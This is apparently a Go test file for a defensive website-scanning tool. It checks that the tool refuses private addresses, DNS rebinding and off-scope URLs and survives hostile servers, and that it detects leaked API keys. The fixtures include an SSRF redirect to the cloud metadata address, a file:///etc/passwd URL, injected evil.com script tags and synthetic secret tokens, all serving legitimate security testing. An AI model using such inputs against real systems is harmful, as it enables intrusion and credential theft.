	t.Run("endless redirects", func(t *testing.T) {
		n := 0
		_, by, _ := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			n++
			http.Redirect(w, r, fmt.Sprintf("/%d", n), 302)
		}))
		if by["loops"].State != Gap || by["csp"].State != Unknown {
			t.Errorf("loops %s, csp %s", by["loops"].State, by["csp"].State)
		}
	})
	t.Run("sends us to a private address", func(t *testing.T) {
		rep, by, _ := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			http.Redirect(w, r, "http://169.254.169.254/latest/meta-data/", 302)
		}))
		if by["csp"].State != Unknown || len(rep.Results) != 45 {
			t.Errorf("csp %s", by["csp"].State)
		}
	})
	t.Run("sends visitors to another site", func(t *testing.T) {
		_, by, _ := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			http.Redirect(w, r, "https://new-name.com/", 301)
		}))
		if by["csp"].State != Unknown || !strings.Contains(by["csp"].Why, "new-name.com") {
			t.Errorf("%s: %s", by["csp"].State, by["csp"].Why)
		}
	})
	t.Run("odd bytes and huge tags", func(t *testing.T) {
		rep, _, _ := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "text/html")
			w.Header().Add("Set-Cookie", "\u202Esess\x7f="+strings.Repeat("A", 9000))
			io.WriteString(w, "<a href='"+strings.Repeat("x", 500000)+"'><script src='https://e\"vil.com;script-src *'></script><script src=https://\u202egpj.evil.com/a.js></script><a "+strings.Repeat("a=1 ", 100000)+">\x00\xff\xfe<script>")
		}))
		b, _ := json.Marshal(rep)
		if bytes.ContainsRune(b, '\u202E') || bytes.Contains(b, []byte{0x7f}) {
			t.Error("control characters reached the report")
		}
		if len(b) > 100_000 {
			t.Errorf("report grew to %d bytes", len(b))
		}
	})
	t.Run("asks us to slow down", func(t *testing.T) {
		n := 0
		_, by, _ := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if n++; n > 10 {
				w.WriteHeader(429)
			}
		}))
		if n > 14 {
			t.Errorf("kept going: %d requests", n)
		}
		if by["files"].State != Unknown {
			t.Errorf("files should be unknown, not %s", by["files"].State)
		}
	})
	t.Run("blocks us", func(t *testing.T) {
		_, by, _ := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Cf-Mitigated", "challenge")
			w.WriteHeader(403)
		}))
		for _, id := range []string{"csp", "files", "keys", "cookies", "thirdparty"} {
			if by[id].State != Unknown {
				t.Errorf("%s: a blocked page can't be called %s", id, by[id].State)
			}
		}
	})
	t.Run("hangs", func(t *testing.T) {
		if testing.Short() {
			t.Skip()
		}
		_, by, took := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "text/html")
			for range 1000 {
				if _, err := w.Write([]byte("a")); err != nil {
					return
				}
				w.(http.Flusher).Flush()
				select {
				case <-r.Context().Done():
					return
				case <-time.After(time.Second):
				}
			}
		}))
		if took > 90*time.Second {
			t.Errorf("a stalling site held us for %s", took)
		}
		if by["files"].State != Unknown {
			t.Errorf("files should be unknown, not %s", by["files"].State)
		}
	})
}

func TestNeverConnectsToPrivateAddresses(t *testing.T) {
	for _, ip := range strings.Fields("127.0.0.1 10.0.0.5 172.16.0.1 192.168.1.1 169.254.169.254 100.64.0.1 0.0.0.0 255.255.255.255 224.0.0.1 198.18.0.1 192.0.2.1 ::1 :: fe80::1 fc00::1 ff02::1 ::ffff:127.0.0.1 ::ffff:10.0.0.1 64:ff9b::7f00:1 2002:7f00:1:: 2001:db8::1 240.0.0.1") {
		if public(netip.MustParseAddr(ip)) {
			t.Errorf("%s was treated as public", ip)
		}
	}
	for _, ip := range strings.Fields("1.1.1.1 185.199.108.153 104.21.3.4 2606:4700::1111 2a00:1450:4001:80b::200e") {
		if !public(netip.MustParseAddr(ip)) {
			t.Errorf("%s was refused", ip)
		}
	}
	// The real dialer, with DNS that answers one public and one private address.
	l := newLab(t)
	l.records["rebind.com 1"] = "93.184.216.34|127.0.0.1"
	look := newLookup(context.Background(), l.net())
	if c, err := dialPublic(context.Background(), look, "rebind.com", "443"); err == nil || !strings.Contains(err.Error(), "private address") {
		t.Errorf("connected: %v %v", c, err)
	}
	if _, err := dialPublic(context.Background(), look, "rebind.com", "8080"); err != errScope {
		t.Errorf("port 8080: %v", err)
	}
}

func TestStaysOnApprovedSite(t *testing.T) {
	l := newLab(t)
	w := newWeb(context.Background(), "site.com", l.net(), func(string) {})
	for _, u := range []string{"https://site.com.evil.com/", "https://evilsite.com/", "https://evil.com/?site.com", "https://site.com@evil.com/", "file:///etc/passwd", "https://site.com:8443/", "ftp://site.com/", "https://127.0.0.1/"} {
		if _, err := w.get(u); err == nil || err != errScope && !strings.Contains(err.Error(), "outside") {
			t.Errorf("%s: %v", u, err)
		}
	}
	if _, err := w.do("POST", "https://site.com/", nil, 1); err == nil || !strings.Contains(err.Error(), "never sends") {
		t.Errorf("POST: %v", err)
	}
	if w.used != 0 {
		t.Errorf("%d refused requests were counted as sent", w.used)
	}
}

func TestCleanHost(t *testing.T) {
	for in, want := range map[string]string{"Example.com": "example.com", " https://www.Example.com/a?b ": "example.com", "shop.example.co.uk.": "shop.example.co.uk", "xn--bcher-kva.com": "xn--bcher-kva.com"} {
		if got, err := CleanHost(in); err != nil || got != want {
			t.Errorf("%q: %q %v", in, got, err)
		}
	}
	for _, in := range []string{"", "localhost", "127.0.0.1", "10.0.0.1", "[::1]", "nas.local", "a b.com", "exa_mple.com", "example", "x.internal", "http://user:pw@/", "-a.com", "a..com", strings.Repeat("a", 64) + ".com", "ex\u200bample.com"} {
		if got, err := CleanHost(in); err == nil {
			t.Errorf("%q was accepted as %q", in, got)
		}
	}
}

func TestNamesIn(t *testing.T) {
	got := NamesIn("client.com", ";; CNAME Records\ninventory.client.com.\t1\tIN\tCNAME\tme.github.io.\n*.client.com. 1 IN A 1.2.3.4\ndefault._domainkey.client.com. 1 IN TXT \"v=DKIM1\"\n<a href='https://SHOP.client.com/x'>shop.client.com</a> notclient.com x.client.com.evil.com client.com")
	if strings.Join(got, " ") != "inventory.client.com shop.client.com" {
		t.Errorf("got %q", got)
	}
}

func TestProof(t *testing.T) {
	l := newLab(t)
	ctx := context.Background()
	l.records["_outpost.site.com 16"] = `"outpost-verify=good"`
	if err := proven(ctx, "dns", "site.com", "good", l.net()); err != nil {
		t.Error(err)
	}
	for _, bad := range []string{"other", "", "goo"} {
		if proven(ctx, "dns", "site.com", bad, l.net()) == nil {
			t.Errorf("accepted token %q", bad)
		}
	}
	// A file proof must come over a trusted certificate, so an interceptor can't fake approval.
	h := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "outpost-verify=good") })
	l.serve("site.com", h, nil, &tls.Config{Certificates: []tls.Certificate{l.leaf("site.com", time.Hour, time.Hour)}})
	if err := proven(ctx, "file", "site.com", "good", l.net()); err == nil {
		t.Error("accepted a file served with a certificate this computer doesn't trust")
	}
}

func TestVersionsAndRecords(t *testing.T) {
	for _, c := range []struct {
		a, b string
		want bool
	}{{"3.4.1", "3.5.0", true}, {"3.5.0", "3.5.0", false}, {"3.10.0", "3.9.1", false}, {"1.9", "1.9.0", false}, {"4.0.0-beta", "4.0.0", true}, {"4.0.0", "4.0.0-beta", false}, {"2", "10", true}} {
		if older(c.a, c.b) != c.want {
			t.Errorf("older(%s, %s) should be %v", c.a, c.b, c.want)
		}
	}
	yahoo := `k=rsa;  p=MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDrEee0Ri4Juz+QfiWYui/E9UGSXau/2P8LjnTD8V4Unn+2FAZVGE3kL23bzeoULYv4PeleB3gfmJiDJOKU3Ns5L4KJAUUHjFwDebt0NP+sBK0VKeTATL2Yr/S3bT/xhy+1xtj4RkdV7fVxTn56Lb4udUnwuxK4V5b5PdOKj/+XcwIDAQAB; n=A 1024 bit key;`
	if b := dkimBits(yahoo); b != 1024 {
		t.Errorf("Yahoo's real key read as %d bits", b)
	}
	l := newLab(t)
	many := "v=spf1"
	for i := range 11 {
		many += fmt.Sprintf(" include:s%d.com", i)
		l.records[fmt.Sprintf("s%d.com 16", i)] = "v=spf1 ip4:1.2.3.4 -all" // Google's unquoted style
	}
	l.records["loop.com 16"] = `"v=spf1 include:loop.com ~all"`
	s := &scanner{look: newLookup(context.Background(), l.net())}
	if n, end := s.spfLookups(many+" ~all", map[string]bool{}, 0); n != 11 || end != "~all" {
		t.Errorf("counted %d lookups ending %s", n, end)
	}
	if n, _ := s.spfLookups("v=spf1 include:loop.com ~all", map[string]bool{}, 0); n > 3 {
		t.Errorf("an SPF loop ran %d times", n)
	}
	b, _ := os.ReadFile("../advisories.json")
	libs, err := readAdvisories(b)
	if err != nil || len(libs) < 70 {
		t.Errorf("%d libraries, %v", len(libs), err)
	}
	total := 0
	for _, l := range libs {
		total += len(l.file) + len(l.content)
		if l.name == "lodash" {
			if got := version(l.content, `a=1,VERSION="4.17.20",b=`+strings.Repeat("x", 90)+`"__lodash_hash_undefined__"`); got != "4.17.20" {
				t.Errorf("minified lodash read as %q", got)
			}
		}
		if l.name == "jquery" {
			for path, want := range map[string]string{"/js/jquery-3.5.0.min.js": "3.5.0", "/ajax/libs/jquery/3.4.1/jquery.min.js": "3.4.1", "/jquery-4.0.0-beta.js": "4.0.0-beta", "/jquery-3.6.0.slim.min.js": "3.6.0", "/jquery.js": ""} {
				if got := version(l.file, path); got != want {
					t.Errorf("%s read as version %q, want %q", path, got, want)
				}
			}
		}
	}
	if total < 317 { // all of them, as of December 2026
		t.Errorf("only %d version patterns are usable", total)
	}
}

// Run with OUTPOST_LIVE=1 to read the real advisory list over the internet.
func TestLiveAdvisories(t *testing.T) {
	if os.Getenv("OUTPOST_LIVE") == "" {
		t.Skip()
	}
	b, err := FetchAdvisories(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	t.Logf("%d bytes", len(b))
}

func TestPaceIsTwoASecond(t *testing.T) {
	n := live()
	if n.interval != 500*time.Millisecond {
		t.Fatalf("the live pace is %s", n.interval)
	}
	w := &web{ctx: context.Background(), interval: 40 * time.Millisecond, log: func(string) {}}
	start := time.Now()
	for range 5 {
		w.spend("x")
	}
	if d := time.Since(start); d < 160*time.Millisecond {
		t.Errorf("five requests took %s", d)
	}
	w.used = maxRequests
	if w.spend("x") != errBudget {
		t.Error("went over the limit")
	}
}

// Run with OUTPOST_SAMPLES=1 to refresh the results that the window tests use.
func TestWriteSamples(t *testing.T) {
	if os.Getenv("OUTPOST_SAMPLES") == "" {
		t.Skip()
	}
	rep, _ := brokenSite(t).run("broken-site.com")
	b, _ := json.MarshalIndent(rep, "", " ")
	if err := os.WriteFile("../testdata/broken.json", b, 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestKeysInEveryScript(t *testing.T) {
	l := newLab(t)
	const h = "bundled.com"
	hex := strings.Repeat("ab12", 16)
	files := map[string]string{
		"/":                  `<title>x</title><link rel="modulepreload" href="/assets/early.js"><script type="module" src="/assets/index-1.js"></script>`,
		"/assets/early.js":   `var a="hf_` + strings.Repeat("AbCdEfGh", 4) + `Ij"`,
		"/assets/index-1.js": `const d=["assets/Login-2.js","node.js","https://other.com/x.js"];import("./gone.js");var m="AIza` + strings.Repeat("Sy3", 11) + `ab"`,
		"/assets/Login-2.js": `import("../deep/three.js")`,
		"/deep/three.js":     `k="sk-or-v1-` + hex + `";import("/deep/four.js")`,
		"/deep/four.js":      `k="dop_v1_` + hex + `"`,
	}
	l.serve(h, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, ok := files[r.URL.Path]
		if !ok {
			w.WriteHeader(404)
			return
		}
		w.Header().Set("Content-Type", map[bool]string{true: "text/html", false: "text/javascript"}[r.URL.Path == "/"])
		fmt.Fprint(w, body)
	}), nil, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, time.Hour, 80*24*time.Hour)}})
	l.records[h+" 6"] = "ns1. host. 1 2 3 4 5"
	_, by := l.run(h)
	got := by["keys"]
	if got.State != Gap || !strings.Contains(got.Proof, "OpenRouter key in /deep/three.js") || !strings.Contains(got.Proof, "Hugging Face token in /assets/early.js") {
		t.Errorf("a key two scripts deep was missed: %+v", got)
	}
	if strings.Contains(got.Proof, "DigitalOcean") || strings.Contains(got.Proof, hex) {
		t.Errorf("went too deep, or showed a key: %s", got.Proof)
	}
}

func TestGoogleKeys(t *testing.T) {
	key := "AIza" + strings.Repeat("Sy3", 11) + "ab"
	for text, want := range map[string]State{
		`<script src="https://maps.googleapis.com/maps/api/js?key=` + key + `">`:           Weak,
		`fetch("https://generativelanguage.googleapis.com/v1beta/models?key=` + key + `")`: Gap,
		`new GoogleGenerativeAI("` + key + `")`:                                            Gap,
		`"` + key + `"` + strings.Repeat(" ", 400) + `the gemini constellation`:            Weak,
		`"AIza` + `SyYOUR_API_KEY_xxxxxxxxxxxxxxxxxxxx"`:                                   Holding,
	} {
		s := &scanner{host: "a.com", pages: []*page{{reply: &reply{URL: &url.URL{Path: "/"}, Body: []byte(text)}}}}
		if got := s.keys(); got.State != want {
			t.Errorf("%s: %s, not %s. %s", text, got.State, want, got.Proof)
		}
	}
}
